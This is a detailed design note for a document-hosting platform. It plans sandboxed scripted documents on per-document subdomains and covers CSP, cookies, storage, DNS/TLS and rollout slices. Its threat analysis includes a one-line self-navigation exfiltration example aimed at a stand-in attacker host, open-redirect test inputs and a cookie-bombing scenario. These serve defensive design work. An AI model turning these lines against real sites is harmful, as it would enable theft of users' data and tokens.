# Separate content domain (+ per-document origins & scripted documents) — design note

**Status:** **deferred — post-V1 (refreshed 2026-12 for pickup, Round 4: Fable review 2 hardening).**
Not built yet; this is the plan of record for when it ships. The motivating
feature is **scripted (JS) documents**, and **per-document origins on a separate
registrable content domain (`<docid>.slopcafe.tech`)** are the security and
storage architecture for them (§1). Within the Interoperable Context initiative,
scripted documents close the gap against the labs' native artifact and site
features — including stateful interactive tools (such as a game damage
calculator) that persist small user state in `localStorage` or `IndexedDB` and
recover it on the next visit.

The whole matter — domain split with per-document origins *and* JS support —
ships as one coherent capability: the split buys nothing a user notices until
scripts turn on, though it lands incrementally behind the `CONTENT_ORIGIN` /
`ALLOW_DOCUMENT_SCRIPTS` config ladder (§5). Three constraints are **locked**
and shape the whole design:

1. **Single-domain must stay a supported deployment.** A deployer who wants one
   origin changes nothing; multi-origin content serving is opt-in and is
   *required only* for JS (§5). Static-only single-domain is the safe default and
   stays byte-identical to today.
2. **Scripted documents must NOT be forced-public.** Private docs are scriptable
   from day one of this feature. This is the constraint that pulls the
   **content-origin capability token** (§6) into the core design rather than a
   follow-up — without it, the cookie boundary would make "private + scripted"
   impossible and JS would be a public-only tier, which we explicitly reject.
   *(Whether to stage private-only vs. both on day one is noted under open
   decisions below.)*
3. **Every document's content is served from its own stable origin,
   `<docid>.slopcafe.tech`.** Per-document origins are the **plan of record**,
   not an optional follow-up. Giving each document its own unguessable subdomain
   on a separate registrable domain is what makes `sandbox="allow-scripts
   allow-same-origin"` safe — unlocking per-document `localStorage` and
   `IndexedDB` for stateful scripted tools while isolating every document from
   `slopcafe.com` and from every other document (§1, §4, §9–§10).

This note follows the shape of [`vector-search-design.md`](vector-search-design.md):
problem → decisions → mechanics → storage & cookies → DNS/TLS → threat model →
deferred. It builds on the three-plane reframing in **GitHub issue #26**, adopts
the per-document origin architecture of
[`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)
§7.1 (cross-referenced in §16), and supersedes the earlier flat-domain
assumption in [`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)
§0/§5/§7 when built.

Throughout, the worked example uses `slopcafe.com` as the **app origin** and
`*.slopcafe.tech` as the **per-document content origins**, where `<docid>` is
the deterministic, DNS-safe encoding of the document's unguessable 128-bit
`public_id` (§4).

---

## Status 2026-12

Audited against `main` (`99b87e2`, 21 migrations, sanitizer `ammonia-v1.8`) as
Kyle picks this back up with the newly registered `slopcafe.tech` content domain
and adopts **per-document origins (`<docid>.slopcafe.tech`)** as the plan of
record (QL-871).

### Key architectural decisions in this refresh

- **Per-document origins (`<docid>.slopcafe.tech`) are the plan of record:**
  Because Slopcafe's existing `public_id` (`PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`)
  is case-sensitive URL-safe base64 containing uppercase letters, `_` (illegal
  in DNS/TLS hostnames), and possible leading/trailing `-`, the subdomain label
  `<docid>` is a deterministic, DNS-safe encoding of `public_id` — either a
  **keyed one-way HMAC label** (`base32(HMAC-SHA256(ORIGIN_LABEL_KEY, public_id))`
  truncated to 128 bits, 26 lowercase base32 chars `[a-z2-7]{26}`, **recommended**
  so `public_id` does not leak in DNS resolver logs or cleartext TLS SNI) or a
  **reversible 27-char lowercase RFC 4648 base32 bijection** (`[a-z2-7]{27}`
  over all 132 sextet bits) (§4.1, Decision #3). Both require zero D1 schema
  migration, are 100% RFC 1123 & wildcard TLS valid, preserve full 128-bit
  entropy, and bind strictly to the route's `:id` before touching D1.
- **One Worker, app Custom Domain + wildcard Workers Route:** Origin isolation
  comes from the browser hostname (`<docid>.slopcafe.tech` ≠ `slopcafe.com`,
  and `<docA>.slopcafe.tech` ≠ `<docB>.slopcafe.tech`), sharing D1 (`META`) and
  R2 (`DOCS`). Because Cloudflare **Workers Custom Domains do not support
  wildcards**, `slopcafe.com` stays `custom_domain = true` while
  `*.slopcafe.tech/*` uses a **Workers Route** backed by a proxied wildcard DNS
  record (`AAAA * → 100::`, Proxied — supported on all plans including Free)
  and covered automatically by Cloudflare's free **Universal SSL** first-level
  wildcard certificate (§4, §12). A zone WAF Custom Rule and Rate Limit on
  `slopcafe.tech` are **PR 2 rollout requirements** so random wildcard traffic
  cannot exhaust the shared Worker request budget (§12).
- **Scripted sandbox gains `allow-same-origin` (still no popups in v1):**
  Scripted versions render with `sandbox="allow-scripts allow-same-origin"` in
  **both** the iframe attribute and the HTTP response CSP `sandbox` directive,
  paired with explicit `worker-src 'none'; child-src 'none'; frame-src 'none';
  object-src 'none'; manifest-src 'none'` (never relying on `default-src`
  fallback when `script-src` is set) and hardening headers (`Permissions-Policy`
  deny-all, `Origin-Agent-Cluster: ?1`, `Cross-Origin-Resource-Policy:
  same-origin`, `X-DNS-Prefetch-Control: off`) (§8–§9). Combining
  `allow-scripts` + `allow-same-origin` is safe here **only** because
  `<docid>.slopcafe.tech` is cross-site from the `slopcafe.com` embedder
  (preventing `window.frameElement` / `window.parent` sandbox escape), unique
  to that single document, and holds zero app credentials. Popups remain off in
  v1, and `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech` is a
  **load-bearing control** that prevents framed self-navigation exfiltration
  (Decision #2, §8, §14).
- **Per-document storage (`localStorage` / `IndexedDB`) with documented
  partitioning, Safari & draft-preview caveats:** Storage is per origin
  (`<docid>.slopcafe.tech`), persists across versions of the same document,
  persists across restarts when framed on Chrome & Firefox (consistent
  `(slopcafe.com, <docid>.slopcafe.tech)` partition — permanently tied to
  `APP_ORIGIN`'s site, and requiring `try/catch` around storage access for
  third-party-cookie-blocked Chrome profiles), and has explicit Safari caveats
  (ephemeral third-party iframe storage across Safari quits; **7-day ITP
  inactivity eviction scoped per registrable domain `slopcafe.tech`**, not per
  origin; separate storage buckets between framed and top-level views). Draft
  previews at `/d/:id/v/:n` omit `allow-same-origin` by default so drafts
  cannot corrupt operator state, backed by a per-origin `Clear-Site-Data:
  "storage"` reset lever (§10).
- **Cookie bombing (`Domain=slopcafe.tech`) is a permanent non-PSL residual:**
  A single scripted doc with `allow-same-origin` can fill the
  `Domain=slopcafe.tech` cookie jar past Cloudflare's 128 KB edge request
  header limit and break **every** `*.slopcafe.tech` host in that browser until
  cookies are cleared. Because the Public Suffix List (PSL) requires ≥2 years
  remaining registration and its guidelines decline small projects not serving
  thousands of users, **PSL is not a realistic fix for SOLO** — and Cloudflare
  Request Header Transform Rules run *after* the 128 KB edge header limit, while
  a JS `Document.prototype.cookie` prelude is bypassable via `about:blank`
  iframes. Consequently, **keeping scripted opt-in operator-only is a required
  security condition** (not just a preference), paired with opportunistic
  `Clear-Site-Data: "cookies"` self-healing on sub-128 KB requests, an optional
  accident-prevention prelude, and manual cookie clearing as the guaranteed
  fallback (Decision #1, §11.1, §14).
- **Static documents at rung 2 & bare apex HSTS preload:** Moving *all*
  browser-framed `/raw` documents to `<docid>.slopcafe.tech` at rung 2 gives
  one uniform framing path and seamless static↔scripted promotion (keeping
  static versions strictly opaque-origin and scriptless), with the honest
  trade-off that a `*.slopcafe.tech` cookie bomb would also disrupt static docs
  (Decision #1 & #9). Because HSTS `includeSubDomains` on one doc origin does
  not protect sibling `<docid>.slopcafe.tech` hosts, real sibling HTTPS
  enforcement requires **HSTS preload**, which requires a proxied `slopcafe.tech`
  apex serving HTTPS and the HSTS header (Decision #4, §12).

### Codebase audit findings (preserved from Rounds 1–2)

- **Worker wrapper stack (`src/index.ts`):**
  `withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))))`.
  `withContentOrigin` must sit **outside `wrapWithOAuth` and `withCors`**
  (sharing `withHeadSupport` on the content branch) so `*.slopcafe.tech` never
  serves `/mcp`, `/token`, `/register`, `/.well-known/oauth-*`, or CORS
  preflights — and in multi-origin mode must exact-match `APP_ORIGIN` host,
  strictly match `<docid>.slopcafe.tech` (single canonical base32 label), and
  return opaque `404` for everything else, including bare `slopcafe.tech`
  (unless an optional bare-apex redirect is configured), multi-level subdomains,
  `*.workers.dev`, and preview URLs (§4, §12).
- **Module layout (#72):** `src/serve.ts` split into `src/serve-policy.ts`,
  `src/serve-shell.ts`, `src/serve.ts`, and `src/serve-retired-slug.ts`, plus
  `src/served-version.ts` (#43); `wrangler.toml` is gitignored
  (`wrangler.toml.example` is tracked and ships `workers_dev = true`); MCP split
  into `src/mcp.ts`, `src/mcp-apps.ts`, `src/mcp-toolset.ts`,
  `src/mcp-tools/*.ts`, and `src/mcp-app-template.html` (§13).
- **Per-version script profile:** because `H` is sanitized at write time per
  version (`src/document-write.ts`), `published_ver` and `current_ver` can
  differ, and both `POST /admin/restore` (`src/backup.ts`) and the identical-write
  no-op collapse key on the write-time sanitize step, the script profile belongs
  on `versions` (like `source_format`), not `documents`, with its own
  `sanitizer_v` stamp and included in the no-op collapse key (§9, §11).
- **Routes, #43 pinning & relative links:** four shells embed `/raw` (`/` via
  `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`), while bundled
  `/docs/*` (`src/platform-docs.ts`) stays static on `slopcafe.com`; public
  `/raw` serves `published_ver` (`SERVED_VER_SQL`); `/d/:id/v/:n/raw` is
  operator-only for *both* public and private docs (so tokens need `"live" |
  "version"` scope); and sanitizer v1.6/v1.7 relative `/d/`, `/s/`, `/docs/`
  links require syntactic `302` redirects on `<docid>.slopcafe.tech` →
  `APP_ORIGIN` for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending
  in `/raw` (§4, §6–§7).
- **Bearer/CORS, all consumers of `H`, MCP Apps, mobile app, backup & search:**
  app-origin Bearer API reads (including `CORS_ALLOWED_ORIGINS` web clients)
  stay on `slopcafe.com` while blocking uncredentialed/cookie browser `/raw`
  renders — and add bare CSP `sandbox` (opaque, zero flags) plus
  `X-Script-Profile` on app-origin `/raw`, `/d/:id`, and `/s/:slug` byte
  responses (§3, §11.2); **every** envelope that returns rendered `H` (`read_document`
  `format:"html"`, `view_document`, HTTP byte/metadata responses) must carry
  `script_profile`; MCP Apps (`docs/design/mcp-apps-design.md`, `view_document`)
  relies on script-free `H` for its shadow-root fallback (`on*=` handlers
  execute via `innerHTML`) and needs its guardrail in PR 3 before any door can
  write scripted versions (§11.3); the **Flutter mobile app** (which claims
  `/d/*` and `/s/*` via App Links / Universal Links in `src/app-links.ts` and
  fetches `H` over Bearer `/s/:slug` & `/d/:id`) must have its HTML renderer
  audited before PR 4 (§11.2); `markdown.rs` already strips `<script>` subtrees;
  `src/backup.ts` (#9), `src/advisories.ts`, and `src/audit.ts` (#62) need
  per-version script profile support (§11.2, §13).

### Decided (plan of record) vs. open decisions for Kyle

**Decided:**
- **Per-document origins (`<docid>.slopcafe.tech`)** are the plan of record,
  with `sandbox="allow-scripts allow-same-origin"` (in both iframe attribute and
  HTTP CSP `sandbox`, no popups in v1) so scripted tools get per-document
  `localStorage` and `IndexedDB`.

**Remaining open decisions before implementation begins:**

1. **HIGH — Cookie bombing (`Domain=slopcafe.tech`) residual & blast-radius
   strategy (PSL is NOT a realistic fix):** Because `slopcafe.tech` is off the
   Public Suffix List (PSL requires ≥2 years registration and declines small
   projects not serving thousands of users), one scripted doc with
   `allow-same-origin` can fill the `Domain=slopcafe.tech` cookie jar past
   Cloudflare's 128 KB edge request header limit (enforced *before* Transform
   Rules and Workers run) and break **every** `*.slopcafe.tech` host in that
   browser until cookies are manually cleared. A JS `Document.prototype.cookie`
   prelude prevents accidents only (bypassable via `about:blank` iframes). See
   §11.1 for the full trade-off matrix. **Recommendation for SOLO v1:** accept
   cookie bombing as a permanent non-PSL residual with **operator-only scripted
   opt-in as a hard security condition** (Decision #7), opportunistic
   `Clear-Site-Data: "cookies"` from `contentHandler` whenever a `Cookie`
   header arrives (auto-healing sub-128 KB leaks without touching
   `localStorage`/`IndexedDB`), an optional accident-prevention cookie prelude,
   and manual `slopcafe.tech` cookie clearing as the recovery fallback (while
   still moving static docs to `*.slopcafe.tech` per Decision #9).
   *Alternatives:* (a) keep static docs on `slopcafe.com` (or a third domain)
   so a `*.slopcafe.tech` cookie bomb cannot disrupt static docs (trades away
   uniform framing & clean static↔scripted promotion); or (b) default scripted
   versions to opaque origin (`sandbox="allow-scripts"`, no `allow-same-origin`)
   and reserve `allow-same-origin` for an explicit `"scripted-stateful"` tier.
2. **HIGH — Top-level `/raw` access & "Open standalone" UX vs. self-navigation:**
   `sandbox` never blocks a context from navigating *itself*, and CSP
   `navigate-to` was **removed from W3C CSP3 with zero browser support**. When
   framed inside `slopcafe.com`, `SHELL_CSP`'s exact `frame-src
   https://<docid>.slopcafe.tech` blocks `location = "https://evil.example/?d=…"`.
   Opened top-level, **nothing** blocks it: a scripted doc can exfiltrate its
   body, typed input, `localStorage`, and `?t=` token in one line and land the
   tab on a phishing page (§8, §14). **Recommendation:** enforce **framed-only
   for private scripted docs** (require `Sec-Fetch-Dest: iframe` on private
   scripted `/raw` responses, keeping `SHELL_CSP`'s exact `frame-src` as the
   load-bearing navigation wall); allow standalone top-level access (and any
   optional "Open standalone" chrome link) for **public scripted docs only**
   (no `?t=` token; typed-input/phishing residual documented). *Honest Safari
   trade-off:* framed-only means private scripted tools do not persist
   `localStorage`/`IndexedDB` across Safari restarts (Chrome and Firefox still
   persist framed storage across restarts, §10). *Alternative:* allow top-level
   standalone for private scripted docs too (restoring Safari persistence for
   private tools) and explicitly accept top-level self-navigation as an
   operator-gated residual in §14.
3. **MEDIUM — `<docid>` subdomain label: keyed one-way HMAC vs. reversible
   base32:** With a reversible base32 label, `public_id` moves out of the
   TLS-encrypted path into cleartext DNS resolver logs and non-ECH TLS SNI —
   and for an unlisted public doc, `public_id` *is* the entire read capability
   (§4.1, §14). **Recommendation:** use a **keyed one-way label**,
   `docOriginLabel(public_id) = base32(HMAC-SHA256(ORIGIN_LABEL_KEY, public_id))`
   truncated to 128 bits (`[a-z2-7]{26}`). Dispatch never needs to invert the
   label — `/d/:id/raw` and `/d/:id/v/:n/raw` already carry `:id` in the path,
   so `contentHandler` computes forward and checks
   `hostLabel === docOriginLabel(pathId)` before touching D1. Zero D1 migration
   and zero `public_id` recovery from DNS/SNI. *Critical operational constraint:*
   `ORIGIN_LABEL_KEY` must be a dedicated permanent secret (distinct from
   `HMAC_PEPPER`/`OPERATOR_TOKEN`) that **must never rotate**, or every
   document's origin changes and all saved `localStorage`/`IndexedDB` state is
   orphaned. *Alternative:* keep the stateless reversible 27-char base32
   bijection (zero extra secret to preserve) and accept DNS/SNI exposure of
   unlisted `public_id`s.
4. **MEDIUM — Bare `slopcafe.tech` apex & HSTS preload (decided together):**
   An HSTS header on `<docA>.slopcafe.tech` with `includeSubDomains` covers
   `*.<docA>.slopcafe.tech` only — **not** sibling `<docB>.slopcafe.tech` (§12).
   Protecting arbitrary sibling doc origins on first visit requires **HSTS
   preload** (`hstspreload.org`), which requires the apex `slopcafe.tech` to
   serve HTTPS, redirect `http://slopcafe.tech` → `https://slopcafe.tech` (same
   host first), and send `Strict-Transport-Security: max-age=31536000;
   includeSubDomains; preload` — conflicting with an unrouted apex with no DNS
   record. **Recommendation:** provision a proxied apex `AAAA @ → 100::` on
   `slopcafe.tech`, enable Always Use HTTPS + zone HSTS (`max-age=31536000;
   includeSubDomains; preload`), return opaque `404` (or an HTTPS `302` →
   `https://slopcafe.com`) on `https://slopcafe.tech`, and submit
   `slopcafe.tech` to `hstspreload.org`. *Alternative:* leave bare
   `slopcafe.tech` unrouted and accept no HSTS preload / no sibling-subdomain
   HSTS coverage.
5. **JS & interactive HTML scope:** inline `<script>` only (`script-src
   'unsafe-inline'`, never `'self'`, paired with explicit `worker-src 'none'`)
   vs `<script type="module">` / CDN imports / `wasm-unsafe-eval`? Admit
   `<button>`, `<input>`, `<select>`, `<textarea>`, `<canvas>`, `<dialog>`
   alongside `<script>`? **Recommendation:** keep `on*=` attributes stripped
   (require `<script>` + `addEventListener`), which also defends
   `#doc-fallback`'s `innerHTML` path (§11.3). Client-side calculators using
   `<input>`/`<button>` + `addEventListener` do **not** need `allow-forms` (§9).
6. **Network, popup & dead-link policy on scripted docs:** keep
   `connect-src 'none'` (blocks `fetch`/XHR/`WebSocket`/`EventSource`/
   `sendBeacon`, plus `webrtc 'block'` where supported, `X-DNS-Prefetch-Control:
   off`, and `'self'` dropped from `img-src`/`font-src` on scripted versions —
   not "zero exfiltration"; see residual channels in §14) vs host allowlist vs
   `connect-src https:`? **Locked for v1 popups:** scripted frames omit
   `allow-popups` and `allow-popups-to-escape-sandbox`, paired with a visible
   "Scripted document" marker in the shell chrome and
   `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (§8–§9).
   **Consequence requiring explicit acceptance:** because scripted frames have
   no `allow-popups` *and* `SHELL_CSP`'s exact `frame-src
   https://<docid>.slopcafe.tech` blocks in-frame navigation to any other
   origin (including `/s/*` redirects to `slopcafe.com`), **scripted documents
   have no working clickable links at all in v1** (neither outbound nor
   cross-document). **Recommendation:** accept dead clickable links in v1
   scripted tools (self-contained widgets/calculators; display copyable URLs if
   needed) rather than weakening popup or `frame-src` boundaries.
7. **Public vs. private rollout & opt-in authority (security-coupled to
   Decision #1):** enable scripted docs for both private and public documents
   from day one (locked constraint #2) or stage private-only first? **Required
   security condition (not just a preference) while `slopcafe.tech` is off the
   PSL:** scripted opt-in **must remain operator-only** (like
   `visibility`/`promote`) — do not relax to agent-declarable while cookie
   bombing (Decision #1) stands.
8. **Per-version vs. per-document script profile & draft preview isolation:**
   **Recommendation:** store the script profile **per version** on `versions`
   (like `source_format`), derive sandbox/CSP from the served version's profile,
   include it in the identical-write collapse key, treat changing it as a
   content write (§9), and render `/d/:id/v/:n` **without `allow-same-origin`
   by default** so unpromoted drafts cannot corrupt the operator's live saved
   state (§10.1).
9. **Static documents at rung 2 (linked to Decision #1):** **Recommendation:**
   move **all** browser-framed `/raw` bytes (static + scripted) to
   `<docid>.slopcafe.tech` at rung 2 (keeping static versions opaque-origin and
   scriptless — uniform framing path, seamless static↔scripted promotion,
   app-origin `/raw` becomes Bearer-only; de-risk PR 2 by shipping with
   `CONTENT_ORIGIN` unset first), accepting Decision #1's trade-off that a
   `*.slopcafe.tech` cookie bomb would also block static docs until cleared.
10. **JS-generated content in `/text`, search, Vectorize & packs:** scripted
    versions whose visible body is constructed by JS will yield empty/sparse
    text from `htmlToMarkdown` (`/text`, FTS5, Vectorize embeddings, context
    packs). Accept that (with authoring guidance to include static semantic
    markup / title / description), or require a non-empty static fallback body?
11. **MCP Apps (`view_document`) handling:** degrade scripted versions to a
    metadata card ("Open on the web") or serve a static-sanitized fallback
    preview (never injecting script-bearing HTML into `#doc-fallback`)?
12. **Relative on-platform links on `<docid>.slopcafe.tech`:** confirm syntactic
    `302` redirects for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not
    ending in `/raw` → `APP_ORIGIN` (recommended for static docs'
    `target="_blank"` links; keeps R2 bytes origin-agnostic while preserving
    `/d/<id>/v/<n>`, `/manage`, and `/text` links).

*(Note: Cloudflare WAF host/path/method filtering and rate-limiting on the
`slopcafe.tech` zone — formerly Decision #11 — are promoted to a **required PR 2
rollout gate** in §12 to protect the shared Worker request budget.)*

### Proposed implementation plan (PR-sized slices)

1. **PR 1 — Config readers, DNS-label helper & pure capability-token core**
   (`src/content-origin.ts`, `src/content-cap.ts`, `src/env.ts`,
   `wrangler.toml.example`): fail-safe config ladder helpers; deterministic
   DNS-safe origin label (`docOriginLabel(publicId, labelKey)` keyed one-way
   26-char base32 HMAC per Decision #3, or lossless 27-char lowercase base32
   bijection `encodeDocOriginLabel`/`decodeDocOriginLabel` if reversible is
   chosen), `docOrigin(env, publicId)`, `parseContentHost(host, env)`
   (**lowercase-then-match**, matching `new URL()` host normalization, while
   rejecting trailing dots, multi-level subdomains, wrong ports, and invalid
   labels); and pure scoped `mintContentCap` / `verifyContentCap` (`pv: 1`,
   `s: "live" | "version"`, `HMAC_PEPPER` + `CAP_EPOCH`, fail-closed if pepper
   unset; verifying signature hex shape `/^[0-9a-f]{64}$/` length-check
   **before** `timingSafeEqual`, exact string `d` matching `PUBLIC_ID_RE`, and
   `v` as a safe integer `>= 1`).
   *Tests:* `test/content-cap.test.mjs` and `test/content-origin.test.mjs`
   (label determinism/uniqueness across the entire `PUBLIC_ID_RE` alphabet
   including uppercase, `_`, leading/trailing `-` — plus round-trip and non-zero
   pad-bit rejection if reversible base32 is chosen; `parseContentHost`
   lowercases hostnames before matching strict `<label>.<content-host>` and
   rejects bare `slopcafe.tech`, multi-level `a.b.slopcafe.tech`,
   `www.slopcafe.tech`, trailing-dot hosts, wrong ports, and unknown hosts;
   token round-trip, expiry, tamper, oversized/non-hex sig rejected before
   compare, non-integer/`< 1` `v` rejected, non-string/mismatched `d` rejected,
   scope/doc/version mismatch, epoch/pepper rotation, empty pepper, config
   ladder).
2. **PR 2 — Outermost host dispatch, token wiring, per-document static serving
   & zone WAF/rollout gate**
   (`src/index.ts`, `src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   wiring `src/content-origin.ts` + `src/content-cap.ts`):
   `withContentOrigin` outside `wrapWithOAuth` + `withCors` (with
   `withHeadSupport`), exact-matching `APP_ORIGIN` host, strictly matching
   `<docid>.slopcafe.tech` for `contentHandler`, and returning opaque `404` for
   every other host (including bare `slopcafe.tech`, multi-level subdomains,
   `*.workers.dev`, and preview URLs); mandatory host-to-path binding
   (`hostLabel === docOriginLabel(pathId)` or `hostPublicId === pathId`)
   checked **before D1** on `/d/:id/raw` and `/d/:id/v/:n/raw`; wiring
   `mintContentCap` into all private/historical app-origin shells
   (`src/serve-shell.ts`, `src/serve.ts`) and `verifyContentCap` into
   `contentHandler`; static content-origin `/raw` responses emitting explicit
   `worker-src 'none'; child-src 'none'; frame-src 'none'; object-src 'none';
   manifest-src 'none'`, CSP `sandbox allow-popups allow-popups-to-escape-sandbox`
   (opaque origin, scriptless), `Permissions-Policy` deny-all,
   `Origin-Agent-Cluster: ?1`, `Cross-Origin-Resource-Policy: same-origin`, and
   `X-DNS-Prefetch-Control: off`; rejecting any content-host request carrying a
   `Service-Worker` header with opaque `404` and never emitting a JavaScript
   MIME type on content hosts; syntactic `302` link redirects (`/s/*`, `/docs`,
   `/docs/*`, and `/d/*` not ending in `/raw`, origin-validated); all four
   shells wired to `https://<docid>.slopcafe.tech/d/:id/raw` with exact per-doc
   `frame-src https://<docid>.slopcafe.tech` in `SHELL_CSP`; app-origin `/raw`
   restricted to Bearer-only in multi-origin mode **with bare CSP `sandbox`**
   (opaque, zero flags) added to app-origin Bearer `/raw`, `/d/:id`, and
   `/s/:slug` byte responses; `/healthz` status block; wildcard route commented
   example in `wrangler.toml.example`.
   *Rollout & zone gate (required before enabling `CONTENT_ORIGIN` in prod):*
   PR 2 is the highest-risk slice (it re-routes all traffic and makes app-origin
   `/raw` Bearer-only in multi-origin mode). **Ship PR 2 with `CONTENT_ORIGIN`
   unset in production first** to prove zero regression in single-domain
   pass-through mode, then enable `CONTENT_ORIGIN` on staging and verify the
   full §12 new-zone checklist on `slopcafe.tech`: proxied wildcard DNS
   (`AAAA * → 100::`) + Workers Route (`*.slopcafe.tech/*`), proxied apex
   (`AAAA @ → 100::`) if HSTS preload is chosen (Decision #4), **WAF Custom Rule
   on host shape/method/path + Rate Limiting rule** protecting the shared Worker
   budget, Universal SSL, Always Use HTTPS + HSTS, and Scrape Shield / Email
   Address Obfuscation / Rocket Loader / Web Analytics RUM / Bot Fight Mode all
   explicitly disabled (never Cloudflare Access).
   *Tests:* unit tests for per-doc CSP builders (exact `frame-src`, explicit
   `worker-src`/`child-src`/`frame-src`/`object-src`/`manifest-src 'none'`, CSP
   `sandbox`, bare `sandbox` on app-origin Bearer `/raw`, new hardening
   headers), host dispatch isolation (content host never emits `Set-Cookie`,
   ignores `Cookie`/`Authorization`, returns `404` on `Service-Worker` header;
   cross-document host/path mismatch `<docA>.slopcafe.tech/d/<docB>/raw` →
   opaque `404` before D1; bare `slopcafe.tech`, `www.slopcafe.tech`,
   `a.b.slopcafe.tech`, `*.workers.dev`, and preview URLs all `404`; `/mcp`,
   `/register`, `/token`, `/authorize`, `/login`, `/admin/*`, `/openapi.json`,
   `/healthz`, `/.well-known/*`, and `OPTIONS` all `404` on content hosts;
   `Host` uppercase normalization, default/custom port, and trailing-dot
   rejection), and redirect safety (targets cannot leave `APP_ORIGIN`:
   `/s//evil.example`, `/d//evil.example`, backslashes; `/d/<id>/v/<n>`,
   `/manage`, `/text` redirect while `/d/*/raw` does not);
   `test/e2e/content-domain.sh` (single-domain byte-identity, public/private/
   historical renders on `<docid>.slopcafe.tech` with minted/verified `?t=`,
   cross-doc host/path mismatch `404`, `#43` `published_ver` pinning, instant
   revoke kill, opaque `404` parity, `If-None-Match` `304` after gate, browser
   test proving static top-level `/raw` runs in an opaque origin
   `window.origin === "null"`).
3. **PR 3 — Schema, scripted sanitizer profile, all-consumer `H` guardrails,
   advisories & backup/restore**
   (`migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
   `src/advisories.ts`, `src/document-write.ts`, `src/document-read.ts`,
   `src/serve.ts`, `src/backup.ts`, `src/contract.ts`, `src/audit.ts`,
   `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
   `src/mcp-app-template.html`, `openapi.json`): per-version script profile on
   `versions` (`versions.script_profile`, CHECK-pinned `'static' | 'scripted'`,
   default `'static'`), separate `sanitize_scripted` profile with its **own**
   version stamp (e.g., `ammonia-scripted-v1.0` — keeping static `sanitize()`
   and static `sanitizer_version()` byte-identical so static re-pushes do not
   mint spurious versions), profile included in `updateDocumentCore`'s
   identical-write collapse key, **`script_profile` added to every envelope
   that returns `H`** (`read_document format:"html"`, `view_document`, version
   history, backup records, plus `X-Script-Profile` header on HTTP Bearer
   `/raw`, `/d/:id`, `/s/:slug`), `view_document` guardrail keeping
   script-bearing `H` out of `#doc-fallback` (landed **before** any scripted
   writes are reachable), advisories, per-version backup/restore preservation,
   contract/OpenAPI, and audit event. **No HTTP, MCP, or admin door can select
   the scripted profile until PR 4.**
   *Tests:* `cargo test` + `bypass_corpus.rs` (static unchanged, scripted
   allowlist enforced, `markdown.rs` drops `<script>`), `test/advisories.test.mjs`,
   `test/contract.test.mjs`, `test/backup-format.test.mjs`, `test/audit.test.mjs`,
   `test/openapi.test.mjs`, `test/mcp-errors.test.mjs` (`view_document`
   guardrail + `read_document format:"html"` `script_profile` echo), and no-op
   collapse test (profile change writes a new version; identical static re-push
   still collapses).
4. **PR 4 — Scripted render gate, CSP/sandbox activation, recovery levers &
   opt-in write doors**
   (*Pre-PR-4 gate:* audit the **Flutter mobile app's HTML renderer** — which
   claims `/d/*` and `/s/*` via App Links / Universal Links and fetches `H` via
   Bearer `/s/:slug` & `/d/:id` — before enabling scripted writes, §11.2.)
   (`src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
   `src/console.ts`, `src/mcp-tools/*`): rung-3 scripted `RAW_CSP` (explicit
   `script-src` without `'self'`, explicit `worker-src 'none'; child-src 'none';
   frame-src 'none'; object-src 'none'; manifest-src 'none'`, explicit
   `connect-src 'none'`, `webrtc 'block'` where supported, `img-src data:`,
   `font-src data:`, CSP `sandbox allow-scripts allow-same-origin` on live
   scripted `/raw`, and opaque `sandbox allow-scripts` without
   `allow-same-origin` by default on `/d/:id/v/:n/raw`) + matching iframe
   `SANDBOX` derived from the **served version's** profile; opportunistic
   `Clear-Site-Data: "cookies"` whenever `contentHandler` sees a non-empty
   `Cookie` header; per-origin "Reset saved state" lever (`Clear-Site-Data:
   "storage"`); `Sec-Fetch-Dest: iframe` gate on private scripted `/raw` if
   Decision #2 Option A is chosen; visible "Scripted document" marker in shell
   chrome (plus optional "Open standalone" link for public scripted docs only
   per Decision #2); `Cross-Origin-Opener-Policy: same-origin` on app-origin
   HTML (`/login`, `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells);
   and operator-only opt-in write controls (required security condition per
   Decision #1 & #7).
   *Tests:* `test/e2e/scripted-docs.sh` + local browser verification matrix
   (rung-3 refusal in single-domain mode; static versions unchanged and
   opaque-origin in multi-origin mode; scripted headers emitting explicit
   `worker-src`/`child-src`/`frame-src`/`object-src`/`manifest-src 'none'`,
   `Permissions-Policy`, `Origin-Agent-Cluster: ?1`, `Cross-Origin-Resource-Policy:
   same-origin`, `X-DNS-Prefetch-Control: off`, and CSP `sandbox allow-scripts
   allow-same-origin` + matching iframe `sandbox`; scripted doc on
   `<docA>.slopcafe.tech` gets real origin
   `window.origin === "https://<docA>.slopcafe.tech"` and persists state in
   `localStorage` and `IndexedDB` across reloads and across a v1 → v2 update;
   scripted doc on `<docB>.slopcafe.tech` cannot read `<docA>`'s `localStorage`
   or `IndexedDB`; `/d/:id/v/:n` draft preview runs opaque by default and cannot
   mutate live storage; scripted doc cannot read `window.parent.document` or
   `window.frameElement` and cannot strip its sandbox; `document.domain = …`
   setter throws; `navigator.serviceWorker.register(...)` and
   `new Worker(URL.createObjectURL(new Blob(...)))` both fail; a `srcdoc` iframe
   created by script inherits sandbox and CSP; **framed self-navigation
   (`location = "https://example.com/"`) is blocked by the shell's exact
   `frame-src`**; **the shell (`src/serve-shell.ts` / `SHELL_SCRIPT`) has no
   `message` event listener** (pinned regression test); **shell attribute vs.
   HTTP header profile mismatch fails safe to static**; `window.open` popups,
   modals, form submissions, and `fetch` are all blocked; mixed-profile
   `published_ver` vs `current_ver` and `/v/:n` rendering; shell "Scripted
   document" badge; COOP on app-origin HTML; `view_document` safe degradation
   and `read_document format:"html"` `script_profile` echo), plus **staging-only
